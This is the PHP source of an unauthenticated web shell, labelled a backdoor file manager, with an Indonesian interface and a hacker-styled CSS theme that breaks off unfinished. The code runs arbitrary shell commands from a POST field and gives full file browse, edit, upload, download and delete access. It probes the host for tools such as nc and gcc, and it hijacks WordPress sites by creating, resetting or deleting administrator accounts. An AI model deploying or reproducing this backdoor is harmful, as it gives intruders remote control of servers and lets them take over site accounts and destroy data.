<?php
// ===================================================
// shell rehan1337 - Backdoor File Manager
// Version: 3.7 (Zero Gate — direct access)
// Author: ++DeepWorm Research Lab
// Access: http://target.com/path/to/this/file.php
// ===================================================

// ---- SET PATH ----
$base_path = isset($_POST['path']) ? $_POST['path'] : (isset($_GET['path']) ? $_GET['path'] : getcwd());
$base_path = realpath($base_path) ?: $base_path;

// ---- Recursive delete ----
function rrmdir($dir) {
    if (is_dir($dir)) {
        $objects = scandir($dir);
        foreach ($objects as $object) {
            if ($object != "." && $object != "..") {
                $p = $dir . DIRECTORY_SEPARATOR . $object;
                if (is_dir($p) && !is_link($p)) rrmdir($p);
                else unlink($p);
            }
        }
        rmdir($dir);
        return true;
    }
    return false;
}

// ---- Human readable size ----
function human_size($bytes) {
    if ($bytes >= 1073741824) return number_format($bytes / 1073741824, 2) . ' GB';
    if ($bytes >= 1048576)    return number_format($bytes / 1048576, 2) . ' MB';
    if ($bytes >= 1024)       return number_format($bytes / 1024, 2) . ' KB';
    return $bytes . ' B';
}

// ---- Extension + badge class ----
function file_ext($name) {
    return strtolower(pathinfo($name, PATHINFO_EXTENSION));
}
function file_type_label($name) {
    $ext = file_ext($name);
    $map = [
        'php'=>'PHP','phtml'=>'PHP','php5'=>'PHP','php7'=>'PHP',
        'html'=>'HTML','htm'=>'HTML','xhtml'=>'HTML',
        'js'=>'JS','mjs'=>'JS','jsx'=>'JS',
        'css'=>'CSS','scss'=>'CSS','sass'=>'CSS',
        'txt'=>'TXT','log'=>'LOG','md'=>'MD',
        'json'=>'JSON','xml'=>'XML','yaml'=>'YML','yml'=>'YML',
        'jpg'=>'IMG','jpeg'=>'IMG','png'=>'IMG','gif'=>'IMG','svg'=>'IMG','webp'=>'IMG','ico'=>'IMG','bmp'=>'IMG',
        'zip'=>'ZIP','rar'=>'ZIP','gz'=>'ZIP','tar'=>'ZIP','7z'=>'ZIP','bz2'=>'ZIP',
        'mp3'=>'AUD','wav'=>'AUD','ogg'=>'AUD','flac'=>'AUD','m4a'=>'AUD',
        'mp4'=>'VID','avi'=>'VID','mkv'=>'VID','mov'=>'VID','webm'=>'VID',
        'pdf'=>'PDF','doc'=>'DOC','docx'=>'DOC','xls'=>'XLS','xlsx'=>'XLS','ppt'=>'PPT','pptx'=>'PPT',
        'csv'=>'CSV','sql'=>'SQL','sh'=>'SH','bash'=>'SH','py'=>'PY','rb'=>'RB','pl'=>'PL','go'=>'GO','rs'=>'RS','java'=>'JAVA','c'=>'C','cpp'=>'CPP','h'=>'C',
        'conf'=>'CFG','ini'=>'CFG','env'=>'ENV','htaccess'=>'HTA','lock'=>'LOCK'
    ];
    return $map[$ext] ?? 'FILE';
}

// ---- SYSTEM INFO HELPERS ----
function sysinfo_disable_functions() {
    $disabled = ini_get('disable_functions');
    if (trim($disabled) == '') return 'All Functions Accessible';
    return $disabled;
}
function sysinfo_check_func($func) {
    if (!function_exists($func)) return false;
    $disabled = array_map('trim', explode(',', ini_get('disable_functions')));
    return !in_array($func, $disabled);
}
function sysinfo_bool($v) { return $v ? 'ON' : 'OFF'; }

function sysinfo_downloader() {
    $out = '';
    if (sysinfo_check_func('curl_init') || sysinfo_check_func('curl_exec')) $out .= 'curl ';
    if (trim(@shell_exec('which wget 2>/dev/null'))) $out .= 'wget ';
    if (sysinfo_check_func('file_get_contents')) $out .= 'fopen ';
    return trim($out) ?: 'NONE';
}
function sysinfo_useful_bins() {
    $bins = ['ld','perl','ruby','tar','gzip','nc','python','python3','gcc','make','awk','sed','curl','wget','bash','sh','zip','unzip'];
    $found = [];
    foreach ($bins as $b) {
        if (trim(@shell_exec("which $b 2>/dev/null"))) $found[] = $b;
    }
    return $found ? implode(' ', $found) : 'NONE';
}
function sysinfo_hdd() {
    $total = @disk_total_space('/');
    $free  = @disk_free_space('/');
    if (!$total || !$free) return 'N/A';
    $used = $total - $free;
    $pct  = round(($used / $total) * 100);
    return 'Total:' . human_size($total) . ' Free:' . human_size($free) . ' [' . $pct . '%]';
}
function sysinfo_user() {
    $uid = function_exists('posix_getuid') ? posix_getuid() : getmyuid();
    $gid = function_exists('posix_getgid') ? posix_getgid() : getmygid();
    $uinfo = function_exists('posix_getpwuid') ? @posix_getpwuid($uid) : null;
    $ginfo = function_exists('posix_getgrgid') ? @posix_getgrgid($gid) : null;
    $uname = $uinfo['name'] ?? (getenv('USER') ?: 'unknown');
    $gname = $ginfo['name'] ?? 'unknown';
    return $uid . ' [ ' . $uname . ' ] Group: ' . $gid . ' [ ' . $gname . ' ]';
}
function sysinfo_kernel() {
    if (!sysinfo_check_func('shell_exec')) return php_uname();
    $out = @shell_exec('uname -a 2>/dev/null');
    return trim($out) ?: php_uname();
}
function sysinfo_software() { return $_SERVER['SERVER_SOFTWARE'] ?? 'Unknown'; }
function sysinfo_openbasedir() {
    $ob = ini_get('open_basedir');
    return $ob !== '' ? $ob : 'NONE';
}
function sysinfo_safe_mode_dir($key) {
    $v = ini_get($key);
    return $v !== '' ? $v : 'NONE';
}

// ---- Find wp-load.php ----
function find_wp_load($base_path) {
    $candidates = [
        $base_path . DIRECTORY_SEPARATOR . 'wp-load.php',
        dirname($base_path) . DIRECTORY_SEPARATOR . 'wp-load.php',
        $base_path . DIRECTORY_SEPARATOR . '..' . DIRECTORY_SEPARATOR . 'wp-load.php',
    ];
    foreach ($candidates as $c) {
        if (file_exists($c)) return realpath($c);
    }
    return false;
}

// ---- Render admin table ----
function render_admin_table() {
    $admins = get_users(['role' => 'administrator']);
    $current_uid = get_current_user_id();

    if (empty($admins)) {
        return "<div class='modal-empty'>ℹ️ Tidak ada user administrator ditemukan.</div>";
    }

    $html  = "<div class='modal-info'>";
    $html .= "<span class='tag tag-cyan'>" . count($admins) . " ADMINISTRATOR</span>";
    $html .= "<span class='tag tag-green'>WP: " . htmlspecialchars(get_bloginfo('name')) . "</span>";
    $html .= "<span class='tag tag-yellow'>URL: " . htmlspecialchars(get_site_url()) . "</span>";
    $html .= "</div>";

    $html .= "<table class='file-table admin-table'>";
    $html .= "<thead><tr><th>ID</th><th>USERNAME</th><th>EMAIL</th><th>REGISTERED</th><th>ROLE</th><th>ACTION</th></tr></thead><tbody>";

    foreach ($admins as $u) {
        $is_self = ((int)$u->ID === (int)$current_uid);
        $role_badge = $is_self
            ? "<span class='badge badge-dir'>YOU</span>"
            : "<span class='badge badge-php'>ADMIN</span>";

        $reset_btn = "<a href='#' class='btn btn-reset' onclick=\"return openResetAdmin("
                   . (int)$u->ID . ", '" . htmlspecialchars(addslashes($u->user_login)) . "');\">RESET</a>";

        $del_btn = $is_self
            ? "<span class='btn btn-disabled'>LOCKED</span>"
            : "<a href='#' class='btn btn-del' onclick=\"return doDeleteAdmin("
              . (int)$u->ID . ", '" . htmlspecialchars(addslashes($u->user_login)) . "');\">DEL</a>";

        $html .= "<tr>";
        $html .= "<td class='mono'>" . (int)$u->ID . "</td>";
        $html .= "<td><span class='fname file'>" . htmlspecialchars($u->user_login) . "</span></td>";
        $html .= "<td class='mono dim'>" . htmlspecialchars($u->user_email) . "</td>";
        $html .= "<td class='mono dim'>" . htmlspecialchars($u->user_registered) . "</td>";
        $html .= "<td>" . $role_badge . "</td>";
        $html .= "<td class='actions'>" . $reset_btn . $del_btn . "</td>";
        $html .= "</tr>";
    }
    $html .= "</tbody></table>";
    $html .= "<div class='modal-note'>💡 <b>RESET</b> = ganti password admin. <b>DEL</b> = hapus admin permanen. Admin terakhir &amp; diri sendiri tidak bisa dihapus.</div>";
    return $html;
}

// ---- LIST DIRECTORY ----
function list_directory($path) {
    $items = @scandir($path);
    if ($items === false) {
        return "<div class='toast error'>Tidak bisa membaca folder: " . htmlspecialchars($path) . "</div>";
    }
    $out = "<table class='file-table'>\n";
    $out .= "<thead><tr><th>TYPE</th><th>NAME</th><th>SIZE</th><th>PERMS</th><th>MODIFIED</th><th>ACTIONS</th></tr></thead><tbody>\n";
    foreach ($items as $item) {
        if ($item == '.' || $item == '..') continue;
        $full = $path . DIRECTORY_SEPARATOR . $item;
        $is_dir = is_dir($full);
        $size = $is_dir ? 'DIR' : human_size(@filesize($full) ?: 0);
        $perms = substr(sprintf('%o', @fileperms($full)), -4);
        $mtime = date('Y-m-d H:i', @filemtime($full) ?: time());
        $name = htmlspecialchars($item);
        $type = $is_dir ? 'DIR' : file_type_label($item);
        $cls  = $is_dir ? 'row-dir' : 'row-file';

        if ($is_dir) {
            $link = "<a class='fname dir' href='?" . http_build_query(['path'=>$full]) . "'>" . $name . "/</a>";
        } else {
            $link = "<span class='fname file'>" . $name . "</span>";
        }

        $actions = "";
        if (!$is_dir) {
            $actions .= "<a class='btn btn-edit' href='?" . http_build_query(['path'=>$path, 'edit'=>$full]) . "'>EDIT</a>";
            $actions .= "<a class='btn btn-rename' href='?" . http_build_query(['path'=>$path, 'rename'=>$full]) . "'>RENAME</a>";
            $actions .= "<a class='btn btn-dl' href='?" . http_build_query(['path'=>$path, 'dl'=>$full]) . "'>GET</a>";
            $actions .= "<a class='btn btn-del' href='?" . http_build_query(['path'=>$path, 'del'=>$full]) . "' onclick='return confirm(\"Hapus file ini?\")'>DEL</a>";
        } else {
            $actions .= "<a class='btn btn-rename' href='?" . http_build_query(['path'=>$path, 'rename'=>$full]) . "'>RENAME</a>";
            $actions .= "<a class='btn btn-rm' href='?" . http_build_query(['path'=>$path, 'rmdir'=>$full]) . "' onclick='return confirm(\"rm -rf folder ini beserta isinya?\")'>RM -RF</a>";
        }

        $out .= "<tr class='$cls'>";
        $out .= "<td class='type-cell'><span class='badge badge-" . strtolower($type) . "'>$type</span></td>";
        $out .= "<td>$link</td>";
        $out .= "<td class='mono'>$size</td>";
        $out .= "<td class='mono'>$perms</td>";
        $out .= "<td class='mono dim'>$mtime</td>";
        $out .= "<td class='actions'>$actions</td>";
        $out .= "</tr>\n";
    }
    $out .= "</tbody></table>\n";
    return $out;
}

// ---- EDIT FILE ----
function edit_file($file) {
    if ($_SERVER['REQUEST_METHOD'] == 'POST' && isset($_POST['save'])) {
        file_put_contents($file, $_POST['content']);
        echo "<div class='toast success'>File tersimpan: " . htmlspecialchars($file) . "</div>";
    }
    $content = file_exists($file) ? htmlspecialchars(file_get_contents($file)) : '';
    $out  = "<div class='editor-head'>";
    $out .= "<span class='dot red'></span><span class='dot yellow'></span><span class='dot green'></span>";
    $out .= "<span class='editor-title'>" . htmlspecialchars($file) . "</span>";
    $out .= "</div>";
    $out .= "<form method='POST' class='editor-form'>";
    $out .= "<textarea name='content' class='editor' spellcheck='false'>$content</textarea>";
    $out .= "<input type='hidden' name='path' value='" . htmlspecialchars(dirname($file)) . "'>";
    $out .= "<div class='editor-actions'><input type='submit' name='save' value='SAVE FILE' class='btn-lg btn-save'></div>";
    $out .= "</form>";
    return $out;
}

// ---- RENAME UI ----
function rename_ui($file) {
    $base = basename($file);
    $dir = dirname($file);
    $out  = "<div class='editor-head'>";
    $out .= "<span class='dot red'></span><span class='dot yellow'></span><span class='dot green'></span>";
    $out .= "<span class='editor-title'>RENAME // " . htmlspecialchars($file) . "</span>";
    $out .= "</div>";
    $out .= "<form method='POST' class='rename-form'>";
    $out .= "<div class='rename-body'>";
    $out .= "<label class='rename-label'>Nama baru</label>";
    $out .= "<input type='text' name='newname' class='rename-input' value='" . htmlspecialchars($base) . "' autocomplete='off'>";
    $out .= "</div>";
    $out .= "<input type='hidden' name='renametarget' value='" . htmlspecialchars($file) . "'>";
    $out .= "<input type='hidden' name='path' value='" . htmlspecialchars($dir) . "'>";
    $out .= "<div class='editor-actions'><input type='submit' name='dorename' value='RENAME' class='btn-lg btn-save'></div>";
    $out .= "</form>";
    return $out;
}

// ---- HANDLE ACTIONS ----
$action_output = '';
$modal_html = '';
$auto_open_modal = false;
$flash_message = '';

if (isset($_GET['del'])) {
    $t = $_GET['del'];
    if (file_exists($t) && is_file($t)) {
        unlink($t);
        $action_output = "<div class='toast success'>File dihapus: " . htmlspecialchars($t) . "</div>";
    }
}
if (isset($_GET['rmdir'])) {
    $t = $_GET['rmdir'];
    if (is_dir($t)) {
        rrmdir($t);
        $action_output = "<div class='toast success'>Folder dihapus (rm -rf): " . htmlspecialchars($t) . "</div>";
    }
}
if (isset($_GET['dl'])) {
    $t = $_GET['dl'];
    if (file_exists($t) && is_file($t)) {
        header('Content-Type: application/octet-stream');
        header('Content-Disposition: attachment; filename="' . basename($t) . '"');
        header('Content-Length: ' . filesize($t));
        readfile($t);
        exit;
    }
}

// Rename handler
if (isset($_POST['dorename']) && isset($_POST['renametarget']) && isset($_POST['newname'])) {
    $target = $_POST['renametarget'];
    $newname = trim($_POST['newname']);
    if ($newname !== '' && file_exists($target)) {
        $newpath = dirname($target) . DIRECTORY_SEPARATOR . $newname;
        if (rename($target, $newpath)) {
            $action_output = "<div class='toast success'>Renamed: " . htmlspecialchars(basename($target)) . " -> " . htmlspecialchars($newname) . "</div>";
        } else {
            $action_output = "<div class='toast error'>Gagal rename.</div>";
        }
    }
}

// Rename UI
if (isset($_GET['rename'])) {
    $rf = $_GET['rename'];
    if (file_exists($rf)) {
        echo "<!DOCTYPE html><html><head><title>RENAME // " . htmlspecialchars(basename($rf)) . "</title>";
        echo "<style>";
        echo "body{background:#08080c;color:#c8c8d0;font-family:'Courier New',monospace;padding:24px;margin:0;}";
        echo "a{color:#00f0ff;text-decoration:none;}a:hover{text-shadow:0 0 8px #00f0ff;}";
        echo ".editor-head{background:#12121a;padding:10px 14px;border:1px solid #1f1f2e;border-bottom:none;display:flex;align-items:center;gap:8px;border-radius:6px 6px 0 0;}";
        echo ".dot{width:12px;height:12px;border-radius:50%;display:inline-block;}";
        echo ".dot.red{background:#ff5f56;}.dot.yellow{background:#ffbd2e;}.dot.green{background:#27c93f;}";
        echo ".editor-title{margin-left:14px;color:#7a7a9a;font-size:13px;}";
        echo ".rename-form{margin:0;}";
        echo ".rename-body{background:#0d0d14;border:1px solid #1f1f2e;border-top:none;padding:30px;display:flex;flex-direction:column;gap:12px;}";
        echo ".rename-label{color:#5a5a7a;font-size:11px;letter-spacing:3px;}";
        echo ".rename-input{background:#05050a;border:1px solid #1f1f2e;color:#00ff9c;padding:14px 16px;font-family:'Courier New',monospace;font-size:16px;outline:none;border-radius:4px;transition:0.2s;}";
        echo ".rename-input:focus{border-color:#00f0ff;box-shadow:0 0 20px -4px #00f0ff;color:#fff;}";
        echo ".editor-actions{padding:18px 0;}";
        echo ".btn-lg{padding:12px 28px;font-family:'Courier New',monospace;font-size:14px;letter-spacing:2px;cursor:pointer;border-radius:4px;border:1px solid;background:transparent;color:#00ff9c;border-color:#00ff9c;transition:0.2s;}";
        echo ".btn-lg:hover{background:#00ff9c;color:#000;box-shadow:0 0 20px #00ff9c;}";
        echo "</style></head><body>";
        echo "<a href='?" . http_build_query(['path'=>dirname($rf)]) . "'>&lt; BACK TO LIST</a><br><br>";
        echo rename_ui($rf);
        echo "</body></html>";
        exit;
    }
}

// Editor UI
if (isset($_GET['edit'])) {
    $ef = $_GET['edit'];
    if (file_exists($ef) && is_file($ef)) {
        echo "<!DOCTYPE html><html><head><title>EDIT // " . htmlspecialchars(basename($ef)) . "</title>";
        echo "<style>";
        echo "body{background:#08080c;color:#c8c8d0;font-family:'Courier New',monospace;padding:24px;margin:0;}";
        echo "a{color:#00f0ff;text-decoration:none;}a:hover{text-shadow:0 0 8px #00f0ff;}";
        echo ".editor-head{background:#12121a;padding:10px 14px;border:1px solid #1f1f2e;border-bottom:none;display:flex;align-items:center;gap:8px;border-radius:6px 6px 0 0;}";
        echo ".dot{width:12px;height:12px;border-radius:50%;display:inline-block;}";
        echo ".dot.red{background:#ff5f56;}.dot.yellow{background:#ffbd2e;}.dot.green{background:#27c93f;}";
        echo ".editor-title{margin-left:14px;color:#7a7a9a;font-size:13px;}";
        echo ".editor-form{margin:0;}";
        echo ".editor{width:100%;box-sizing:border-box;min-height:65vh;background:#0d0d14;color:#00ff9c;border:1px solid #1f1f2e;border-top:none;padding:18px;font-family:'Courier New',monospace;font-size:14px;line-height:1.6;outline:none;resize:vertical;}";
        echo ".editor:focus{box-shadow:0 0 0 1px #00f0ff inset;}";
        echo ".editor-actions{padding:14px 0;}";
        echo ".btn-lg{padding:12px 28px;font-family:'Courier New',monospace;font-size:14px;letter-spacing:2px;cursor:pointer;border-radius:4px;border:1px solid;background:transparent;color:#00ff9c;border-color:#00ff9c;transition:0.2s;}";
        echo ".btn-lg:hover{background:#00ff9c;color:#000;box-shadow:0 0 20px #00ff9c;}";
        echo "</style></head><body>";
        echo "<a href='?" . http_build_query(['path'=>dirname($ef)]) . "'>&lt; BACK TO LIST</a><br><br>";
        echo edit_file($ef);
        echo "</body></html>";
        exit;
    }
}

if ($_SERVER['REQUEST_METHOD'] == 'POST' && isset($_FILES['uploaded'])) {
    $target_file = $base_path . DIRECTORY_SEPARATOR . basename($_FILES['uploaded']['name']);
    if (move_uploaded_file($_FILES['uploaded']['tmp_name'], $target_file)) {
        $action_output = "<div class='toast success'>Upload sukses: " . htmlspecialchars(basename($_FILES['uploaded']['name'])) . "</div>";
    } else {
        $action_output = "<div class='toast error'>Upload gagal.</div>";
    }
}

if (isset($_POST['cmd']) && $_POST['cmd'] !== '') {
    $cmd = $_POST['cmd'];
    $output = shell_exec($cmd . ' 2>&1');
    $action_output .= "<div class='term'><div class='term-head'><span class='prompt'>root@rehan1337</span>:<span class='path'>~</span>$ " . htmlspecialchars($cmd) . "</div><pre class='term-body'>" . htmlspecialchars($output) . "</pre></div>";
}

if (isset($_POST['newfile']) && $_POST['newfile'] !== '') {
    $nf = $base_path . DIRECTORY_SEPARATOR . $_POST['newfile'];
    file_put_contents($nf, '');
    $action_output .= "<div class='toast success'>File dibuat: " . htmlspecialchars($_POST['newfile']) . "</div>";
}

if (isset($_POST['newdir']) && $_POST['newdir'] !== '') {
    $nd = $base_path . DIRECTORY_SEPARATOR . $_POST['newdir'];
    mkdir($nd, 0755);
    $action_output .= "<div class='toast success'>Folder dibuat: " . htmlspecialchars($_POST['newdir']) . "</div>";
}

// ---- WP CREATE ADMIN ----
if (isset($_POST['wp_create_admin'])) {
    $wp_user  = trim($_POST['wp_user']);
    $wp_pass  = trim($_POST['wp_pass']);
    $wp_email = trim($_POST['wp_email']);

    $term  = "<div class='term'>";
    $term .= "<div class='term-head'><span class='prompt'>wp-admin</span>:<span class='path'>~</span>$ wp create-admin --user=" . htmlspecialchars($wp_user) . "</div>";
    $term .= "<pre class='term-body'>";

    if ($wp_user === '' || $wp_pass === '' || $wp_email === '') {
        $term .= "❌ Semua field wajib diisi (username, password, email).\n";
        $term .= "</pre></div>";
        $action_output .= $term;
    } else {
        $wp_load = find_wp_load($base_path);
        if (!$wp_load) {
            $term .= "❌ wp-load.php tidak ditemukan.\n";
            $term .= "    Dicari di: " . htmlspecialchars($base_path) . "\n";
            $term .= "    Pastikan current path ada di root WordPress.\n";
            $term .= "</pre></div>";
            $action_output .= $term;
        } else {
            $term .= "📂 Found: " . htmlspecialchars($wp_load) . "\n\n";
            ob_start();
            require_once($wp_load);
            ob_end_clean();

            if (username_exists($wp_user)) {
                $existing = get_user_by('login', $wp_user);
                wp_set_password($wp_pass, $existing->ID);
                $uid = $existing->ID;
                $term .= "♻️  User '" . htmlspecialchars($wp_user) . "' sudah ada, password direset.\n";
            } else {
                $uid = wp_create_user($wp_user, $wp_pass, $wp_email);
                if (is_wp_error($uid)) {
                    $term .= "❌ Gagal: " . htmlspecialchars($uid->get_error_message()) . "\n";
                    $uid = null;
                } else {
                    $term .= "✅ User '" . htmlspecialchars($wp_user) . "' berhasil dibuat (ID: $uid).\n";
                }
            }

            if ($uid) {
                $u = new WP_User($uid);
                $u->set_role('administrator');
                $term .= "👑 Role: administrator\n";
                $term .= "🔑 Login: " . htmlspecialchars($wp_user) . " / " . htmlspecialchars($wp_pass) . "\n";
                $term .= "📧 Email: " . htmlspecialchars($wp_email) . "\n\n";
                $term .= "⚠️  HAPUS script ini setelah selesai!\n";
                $action_output = "<div class='toast success'>WP Admin dibuat/reset: " . htmlspecialchars($wp_user) . "</div>" . $term . "</pre></div>";
                $term = '';
            }
            if ($term !== '') {
                $term .= "</pre></div>";
                $action_output .= $term;
            }
        }
    }
}

// ---- WP LIST ADMINS ----
if (isset($_POST['wp_list_admins'])) {
    $auto_open_modal = true;

    $wp_load = find_wp_load($base_path);
    if (!$wp_load) {
        $modal_html = "<div class='modal-empty'>❌ wp-load.php tidak ditemukan.<br><br>Pastikan current path ada di root WordPress.</div>";
    } else {
        ob_start();
        require_once($wp_load);
        ob_end_clean();
        $modal_html = render_admin_table();
    }
}

// ---- WP DELETE ADMIN ----
if (isset($_POST['wp_delete_admin'])) {
    $del_id   = trim($_POST['del_id'] ?? '');
    $del_user = trim($_POST['del_user'] ?? '');

    $term  = "<div class='term'>";
    $term .= "<div class='term-head'><span class='prompt'>wp-admin</span>:<span class='path'>~</span>$ wp user delete "
           . htmlspecialchars($del_id !== '' ? "id=$del_id" : "login=$del_user") . " --yes</div>";
    $term .= "<pre class='term-body'>";

    if ($del_id === '' && $del_user === '') {
        $term .= "❌ Isi salah satu: User ID atau Username.\n";
    } else {
        $wp_load = find_wp_load($base_path);
        if (!$wp_load) {
            $term .= "❌ wp-load.php tidak ditemukan.\n";
        } else {
            ob_start();
            require_once($wp_load);
            ob_end_clean();

            if ($del_id !== '') {
                $target = get_user_by('id', (int)$del_id);
            } else {
                $target = get_user_by('login', $del_user);
            }

            if (!$target) {
                $term .= "❌ User tidak ditemukan.\n";
            } elseif (!in_array('administrator', (array)$target->roles, true)) {
                $term .= "⚠️  User '" . htmlspecialchars($target->user_login) . "' bukan administrator. Dibatalkan.\n";
            } elseif ((int)$target->ID === (int)get_current_user_id()) {
                $term .= "⚠️  Tidak bisa hapus diri sendiri (ID: " . $target->ID . ").\n";
            } elseif (count(get_users(['role' => 'administrator'])) <= 1) {
                $term .= "⚠️  Ini administrator terakhir. Dibatalkan (biar WP gak lockout).\n";
            } else {
                require_once(ABSPATH . 'wp-admin/includes/user.php');
                $deleted = wp_delete_user($target->ID);
                if ($deleted) {
                    $term .= "✅ User '" . htmlspecialchars($target->user_login)
                          . "' (ID: " . $target->ID . ") berhasil dihapus.\n";
                    $flash_message = "Admin dihapus: " . htmlspecialchars($target->user_login);
                } else {
                    $term .= "❌ Gagal menghapus user.\n";
                }
            }
        }
    }
    $term .= "</pre></div>";
    $action_output .= $term;

    $auto_open_modal = true;
    $wp_load = find_wp_load($base_path);
    if ($wp_load) {
        ob_start();
        require_once($wp_load);
        ob_end_clean();
        $modal_html = render_admin_table();
    } else {
        $modal_html = "<div class='modal-empty'>❌ wp-load.php tidak ditemukan.</div>";
    }
}

// ---- WP RESET ADMIN PASSWORD ----
if (isset($_POST['wp_reset_admin'])) {
    $rs_id   = trim($_POST['reset_id']   ?? '');
    $rs_user = trim($_POST['reset_user'] ?? '');
    $rs_pass = trim($_POST['reset_pass'] ?? '');

    $term  = "<div class='term'>";
    $term .= "<div class='term-head'><span class='prompt'>wp-admin</span>:<span class='path'>~</span>$ wp user update "
           . htmlspecialchars($rs_id !== '' ? "id=$rs_id" : "login=$rs_user") . " --user_pass=***</div>";
    $term .= "<pre class='term-body'>";

    if ($rs_pass === '') {
        $term .= "❌ Password baru wajib diisi.\n";
    } elseif (strlen($rs_pass) < 6) {
        $term .= "❌ Password minimal 6 karakter.\n";
    } else {
        $wp_load = find_wp_load($base_path);
        if (!$wp_load) {
            $term .= "❌ wp-load.php tidak ditemukan.\n";
        } else {
            ob_start();
            require_once($wp_load);
            ob_end_clean();

            if ($rs_id !== '') {
                $target = get_user_by('id', (int)$rs_id);
            } else {
                $target = get_user_by('login', $rs_user);
            }

            if (!$target) {
                $term .= "❌ User tidak ditemukan.\n";
            } elseif (!in_array('administrator', (array)$target->roles, true)) {
                $term .= "⚠️  User '" . htmlspecialchars($target->user_login) . "' bukan administrator. Dibatalkan.\n";
            } else {
                wp_set_password($rs_pass, $target->ID);
                $term .= "✅ Password user '" . htmlspecialchars($target->user_login)
                      . "' (ID: " . $target->ID . ") berhasil direset.\n";
                $term .= "🔑 Login: " . htmlspecialchars($target->user_login) . " / " . htmlspecialchars($rs_pass) . "\n";
                $flash_message = "Password direset: " . htmlspecialchars($target->user_login);
            }
        }
    }
    $term .= "</pre></div>";
    $action_output .= $term;

    $auto_open_modal = true;
    $wp_load = find_wp_load($base_path);
    if ($wp_load) {
        ob_start();
        require_once($wp_load);
        ob_end_clean();
        $modal_html = render_admin_table();
    } else {
        $modal_html = "<div class='modal-empty'>❌ wp-load.php tidak ditemukan.</div>";
    }
}
?>
<!DOCTYPE html>
<html lang="id">
<head>
<meta charset="UTF-8">
<title>shell rehan1337</title>
<style>
* { box-sizing: border-box; }
html, body { margin: 0; padding: 0; }
body {
    background: #05050a;
    color: #c8c8d0;
    font-family: 'Courier New', monospace;
    min-height: 100vh;
    padding: 24px;
    position: relative;
    overflow-x: hidden;
}
#matrix {
    position: fixed;
    top: 0; left: 0;
    width: 100%; height: 100%;
    z-index: 0;
    opacity: 0.13;
    pointer-events: none;
}
body::after {
    content: "";
    position: fixed;
    top: 0; left: 0;
    width: 100%; height: 100%;
    background: repeating-linear-gradient(
        0deg,
        rgba(0, 255, 255, 0.03) 0px,
        rgba(0, 255, 255, 0.03) 1px,
        transparent 1px,
        transparent 3px
    );
    pointer-events: none;
    z-index: 999;
    mix-blend-mode: overlay;
}
.wrap { position: relative; z-index: 2; max-width: 1400px; margin: 0 auto; }
.header {
    display: flex;
    align-items: center;
    justify-content: space-between;
    flex-wrap: wrap;
    gap: 14px;
    margin-bottom: 22px;
    padding-bottom: 18px;
    border-bottom: 1px solid #14141f;
}
.brand { display: flex; align-items: baseline; gap: 12px; }
.brand h1 {
    font-size: 34px;
    margin: 0;
    letter-spacing: 3px;
    font-weight: 900;
    position: relative;
    animation: rgbText 3s linear infinite;
    text-shadow: 0 0 10px currentColor, 0 0 30px currentColor;
}
.brand h1::after {
    content: attr(data-text);
    position: absolute;
    left: 2px; top: 0;
    color: #ff0066;
    text-shadow: 0 0 8px #ff0066;
    opacity: 0;
    animation: glitch 4s infinite;
}
@keyframes glitch {
    0%, 92%, 100% { opacity: 0; clip-path: inset(0 0 0 0); }
    93% { opacity: 0.8; clip-path: inset(10% 0 60% 0); transform: translate(-3px, 0); }
    94% { opacity: 0.8; clip-path: inset(70% 0 5% 0); transform: translate(3px, 0); }
    95% { opacity: 0.8; clip-path: inset(30% 0 40% 0); transform: translate(-2px, 0); }
    96% { opacity: 0; }
}
@keyframes rgbText {
    0%   { color: #ff0000; }
    16%  { color: #ff8800; }
    33%  { color: #ffee00; }
    50%  { color: #00ff44; }
    66%  { color: #00f0ff; }
    83%  { color: #8800ff; }
    100% { color: #ff0088; }
}
.brand .ver {
    font-size: 11px;
    color: #ff0066;
    letter-spacing: 3px;
    border: 1px solid #ff0066;
    padding: 3px 8px;
    border-radius: 2px;
    animation: rgbText 2s linear infinite;
    box-shadow: 0 0 10px currentColor;
}
.status {
    display: flex;
    gap: 16px;
    font-size: 11px;
    color: #5a5a7a;
    letter-spacing: 1px;
}
.status .live {
    display: inline-flex;
    align-items: center;
    gap: 6px;
    color: #00ff9c;
}
.status .live::before {
    content: "";
    width: 8px; height: 8px;
    background: #00ff9c;
    border-radius: 50%;
    box-shadow: 0 0 10px #00ff9c;
    animation: pulseDot 1.5s infinite;
}
@keyframes pulseDot {
    0%, 100% { opacity: 1; transform: scale(1); }
    50% { opacity: 0.4; transform: scale(0.7); }
}
.sysinfo {
    background: linear-gradient(180deg, #0a0a14 0%, #05050a 100%);
    border: 1px solid #1a1a28;
    border-left: 3px solid #00ff9c;
    border-radius: 6px;
    padding: 0;
    margin-bottom: 20px;
    overflow: hidden;
    box-shadow: 0 0 30px -12px #00ff9c;
}
.sysinfo-header {
    display: flex;
    align-items: center;
    justify-content: space-between;
    padding: 12px 18px;
    background: #0d0d16;
    border-bottom: 1px solid #1a1a28;
}
.sysinfo-title {
    font-size: 11px;
    letter-spacing: 4px;
    color: #00ff9c;
    text-shadow: 0 0 8px #00ff9c;
}
.sysinfo-badge {
    font-size: 10px;
    letter-spacing: 2px;
    color: #ffaa00;
    border: 1px solid rgba(255,170,0,0.5);
    padding: 3px 10px;
    border-radius: 3px;
    box-shadow: 0 0 10px -2px #ffaa00;
}
.sysinfo-grid {
    display: grid;
    grid-template-columns: repeat(auto-fit, minmax(420px, 1fr));
    gap: 0;
}
.si-row {
    display: flex;
    align-items: flex-start;
    gap: 14px;
    padding: 10px 18px;
    border-bottom: 1px solid #0f0f18;
    font-size: 12.5px;
    line-height: 1.6;
}
.si-row:hover { background: #0d0d16; }
.si-wide { grid-column: 1 / -1; }
.si-label {
    flex: 0 0 130px;
    color: #5a5a7a;
    letter-spacing: 2px;
    font-size: 10px;
    padding-top: 3px;
    text-transform: uppercase;
}
.si-value {
    color: #d0d0d8;
    word-break: break-all;
    flex: 1;
}
.si-value .mono-dim {
    color: #7a7a9a;
    font-size: 12px;
}
.tag {
    display: inline-block;
    font-size: 10px;
    padding: 2px 8px;
    border-radius: 3px;
    letter-spacing: 1px;
    font-weight: bold;
    border: 1px solid;
    margin: 0 2px;
}
.tag-cyan    { color: #00f0ff; border-color: #00f0ff; background: rgba(0,240,255,0.08); }
.tag-green   { color: #00ff9c; border-color: #00ff9c; background: rgba(0,255,156,0.08); }
.tag-red     { color: #ff3366; border-color: #ff3366; background: rgba(255,51,102,0.08); }
.tag-yellow  { color: #ffaa00; border-color: #ffaa00; background: rgba(255,170,0,0.08); }
.tag-magenta { color: #ff00aa; border-color: #ff00aa; background: rgba(255,0,170,0.08); }
